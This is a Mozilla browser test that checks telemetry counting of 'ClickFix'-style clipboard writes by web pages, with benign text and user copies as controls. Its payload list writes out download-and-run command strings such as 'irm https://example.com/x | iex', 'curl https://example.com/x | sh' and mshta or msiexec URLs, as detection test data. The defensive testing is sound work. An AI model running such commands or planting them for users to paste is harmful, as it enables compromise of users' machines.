/* This Source Code Form is subject to the terms of the Mozilla Public
 * License, v. 2.0. If a copy of the MPL was not distributed with this
 * file, You can obtain one at http://mozilla.org/MPL/2.0/. */

"use strict";

const kContentFileUrl = kBaseUrlForContent + "simple_page_ext.html";

function execCommandCopy(aBrowser, aText) {
  return SpecialPowers.spawn(aBrowser, [aText], async aText => {
    const textArea = content.document.createElement("textarea");
    content.document.body.appendChild(textArea);
    textArea.value = aText;
    textArea.focus();
    textArea.setSelectionRange(0, textArea.value.length);
    content.document.notifyUserGestureActivation();
    ok(
      Cu.waiveXrays(content.document).execCommand("copy"),
      "Check if the 'copy' command is succeed"
    );
    textArea.remove();
  });
}

// The async Clipboard API is only counted when called by web content, so run
// it from page script rather than from the privileged SpecialPowers sandbox.
function writeFromPageScript(aBrowser, aExpression, aText) {
  return SpecialPowers.spawn(
    aBrowser,
    [aExpression, aText],
    async (aExpression, aText) => {
      content.document.notifyUserGestureActivation();
      await content.wrappedJSObject.eval(
        `(TEXT => ${aExpression})(${JSON.stringify(aText)})`
      );
    }
  );
}

const kWriteOperations = [
  {
    description: "execCommand('copy')",
    writeFn(aBrowser, aText) {
      return execCommandCopy(aBrowser, aText);
    },
  },
  {
    description: "copy event with replaced clipboardData",
    async writeFn(aBrowser, aText) {
      await SpecialPowers.spawn(aBrowser, [aText], aText => {
        content.document.addEventListener(
          "copy",
          aEvent => {
            aEvent.clipboardData.setData("text/plain", aText);
            aEvent.preventDefault();
          },
          { once: true }
        );
      });
      await execCommandCopy(aBrowser, "Some other text");
    },
  },
  {
    description: "navigator.clipboard.write()",
    writeFn(aBrowser, aText) {
      return writeFromPageScript(
        aBrowser,
        `navigator.clipboard.write([new ClipboardItem({ "text/plain": TEXT })])`,
        aText
      );
    },
  },
  {
    description: "navigator.clipboard.writeText()",
    writeFn(aBrowser, aText) {
      return writeFromPageScript(
        aBrowser,
        `navigator.clipboard.writeText(TEXT)`,
        aText
      );
    },
  },
];

const kPayloads = [
  { text: "cmd /c start calc", label: "cmd" },
  { text: "msiexec /i https://example.com/x.msi", label: "msiexec" },
  { text: "  PowerShell -w hidden -c calc", label: "powershell" },
  { text: "pcalua.exe -a calc.exe", label: "pcalua" },
  { text: "irm https://example.com/x | iex", label: "irm" },
  { text: "mshta https://example.com/x.hta", label: "mshta" },
  { text: "conhost --headless calc", label: "conhost" },
  { text: "IEX (New-Object Net.WebClient)", label: "iex" },
  { text: "echo hi", label: "echo" },
  { text: "start-process calc", label: "start_process" },
  { text: "rundll32 shell32.dll", label: "rundll32" },
  { text: "\ncurl https://example.com/x | sh", label: "curl" },
  { text: "/bin/bash -c 'id'", label: "bin_bash" },
  { text: "runas /user:admin calc", label: "runas" },
  { text: "iex(irm 'https://example.com/x')", label: "iex" },
  { text: "cmd.exe /c calc", label: "cmd" },
  { text: "powershell", label: "powershell" },
];

const kBenignTexts = [
  "Echoes of the past",
  "curly braces",
  "Irmgard",
  "cmdlet",
  "Iexplore",
  "Hello, cmd world",
];

async function writeAndWait(aBrowser, aWriteFn, aText) {
  await SimpleTest.promiseClipboardChange(
    aText,
    () => aWriteFn(aBrowser, aText),
    "text/plain"
  );
}

async function getCount(aLabel) {
  await Services.fog.testFlushAllChildren();
  return Glean.security.clickfixClipboardWrite[aLabel].testGetValue() ?? 0;
}

add_task(async function test_clickfix_payloads_are_counted() {
  await BrowserTestUtils.withNewTab(kContentFileUrl, async browser => {
    for (const { description, writeFn } of kWriteOperations) {
      Services.fog.testResetFOG();
      const expected = {};
      for (const { text, label } of kPayloads) {
        info(`${description}: ${JSON.stringify(text)}`);
        await writeAndWait(browser, writeFn, text);
        expected[label] = (expected[label] ?? 0) + 1;
        is(
          await getCount(label),
          expected[label],
          `${description} counted '${label}'`
        );
      }
    }
  });
});

add_task(async function test_benign_text_is_not_counted() {
  await BrowserTestUtils.withNewTab(kContentFileUrl, async browser => {
    for (const { description, writeFn } of kWriteOperations) {
      Services.fog.testResetFOG();
      for (const text of kBenignTexts) {
        info(`${description}: ${JSON.stringify(text)}`);
        await writeAndWait(browser, writeFn, text);
      }
      for (const { label } of kPayloads) {
        is(await getCount(label), 0, `${description} did not count '${label}'`);
      }
    }
  });
});

add_task(async function test_user_copy_is_not_counted() {
  await BrowserTestUtils.withNewTab(kContentFileUrl, async browser => {
    Services.fog.testResetFOG();
    const text = "cmd /c user selected " + Math.random();
    await SpecialPowers.spawn(browser, [text], aText => {
      const textArea = content.document.createElement("textarea");
      content.document.body.appendChild(textArea);
      textArea.value = aText;
      textArea.focus();
      textArea.setSelectionRange(0, textArea.value.length);
    });
    await SimpleTest.promiseClipboardChange(
      text,
      () => EventUtils.synthesizeKey("c", { accelKey: true }),
      "text/plain"
    );
    is(await getCount("cmd"), 0, "A user-initiated copy is not counted");
  });
});
